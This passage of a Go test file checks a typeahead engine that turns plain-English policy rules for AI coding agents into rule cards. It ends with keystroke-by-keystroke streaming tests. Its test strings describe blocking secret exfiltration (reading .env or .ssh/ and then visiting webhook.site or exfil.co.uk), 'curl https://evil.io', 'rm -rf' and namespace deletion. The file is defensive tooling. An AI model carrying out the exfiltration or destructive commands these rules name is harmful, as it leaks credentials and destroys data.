		byCohortPass[tc.Cohort]++
	}

	elapsed := time.Since(startAll)
	avgUS := float64(elapsed.Microseconds()) / float64(len(cases))
	t.Logf("500-Case Semantic Benchmark Summary: %d/%d passed in %s (avg %.1f µs / %.3f ms per keystroke)",
		len(cases)-len(failures), len(cases), elapsed.Round(time.Millisecond), avgUS, avgUS/1000.0)
	for _, cohort := range []string{
		"C1_LowLevel_Shell", "C2_LowLevel_Files", "C3_LowLevel_Net_MCP_Door",
		"C4_MidLevel_Concepts", "C5_HighLevel_Policies", "C6_Spend_Limits",
		"C7_MultiHop_Chains", "C8_Nested_Compound_SubRules", "C9_Passive_Polite_Idioms",
		"C10_Guards_Questions_Prefixes",
	} {
		t.Logf("  %-30s %d / %d", cohort, byCohortPass[cohort], byCohortTotal[cohort])
	}

	if len(failures) > 0 {
		limit := min(len(failures), 60)
		t.Fatalf("%d / 500 semantic use cases failed (showing first %d):\n%s",
			len(failures), limit, strings.Join(failures[:limit], "\n"))
	}
}

func TestRealtimeProgressiveKeystrokeStreaming(t *testing.T) {
	// Stream 25 complex sentences character-by-character (~1,600+ real-time intermediate keystrokes)
	// verifying zero panics, valid non-overlapping UTF-8 rune highlight spans at every single keystroke,
	// and readyToSave=true when the final character lands.
	streams := []string{
		"please block browsing when i have no funds",
		"If Hermes (reads .env or reads .ssh/) and visits webhook.site without approval, block it in finance",
		"Prevent Cursor from reading .env, editing Dockerfile, or visiting webhook.site",
		"Only allow Claude Code to edit production.yaml when approved",
		"Block “rm -rf /tmp/cache” in build",
		"Cap OpenClaw at € 150 in trading",
		"When triggered by prompt injection and running unattended, freeze all file edits",
		".env must never be read by Hermes in finance",
		"Can you please block kubectl delete namespace production in k8s-prod?",
		"Hermes reads .ssh/ => visits exfil.co.uk without approval -> block it in secops",
		"Forbid MCP tool stripe.refund in billing",
		"Keep untrusted bots out of memory",
		"Never leak secrets",
		"Enable read-only mode in docs",
		"Block curl https://evil.io when running in background in ci",
		"if hermes reads gemini, i must give the approval",
		"Ask me before Hermes reads gemini",
		"Hermes needs my approval to read gemini",
		"Never let hermes look at gemini unless i say so",
	}

	totalKeystrokes := 0
	start := time.Now()
	for _, full := range streams {
		runes := []rune(full)
		locked := ""
		for k := 1; k <= len(runes); k++ {
			prefix := string(runes[:k])
			totalKeystrokes++
			res := EvaluateRuleTypeahead(TypeaheadRequest{
				Input:          prefix,
				Space:          "personal",
				LockedTemplate: locked,
			})
			if res.Status == "card" {
				locked = res.TemplateKind
			} else {
				locked = ""
			}
			for idx, h := range res.Highlights {
				if h.Start < 0 || h.End <= h.Start || h.End > k {
					t.Fatalf("prefix %q: out-of-bounds highlight [%d,%d) for runeLen=%d", prefix, h.Start, h.End, k)
				}
				if idx > 0 && h.Start < res.Highlights[idx-1].End {
					t.Fatalf("prefix %q: overlapping highlights %+v", prefix, res.Highlights)
				}
			}
			if k == len(runes) && (res.Status != "card" || res.Card == nil || !res.Card.ReadyToSave) {
				t.Fatalf("completed stream %q failed to reach readyToSave card: status=%q card=%+v", full, res.Status, res.Card)
			}
		}
	}
	elapsed := time.Since(start)
	t.Logf("Streamed %d progressive real-time keystrokes across %d complex rules in %s (avg %.1f µs/keystroke)",
		totalKeystrokes, len(streams), elapsed.Round(time.Millisecond), float64(elapsed.Microseconds())/float64(totalKeystrokes))
}
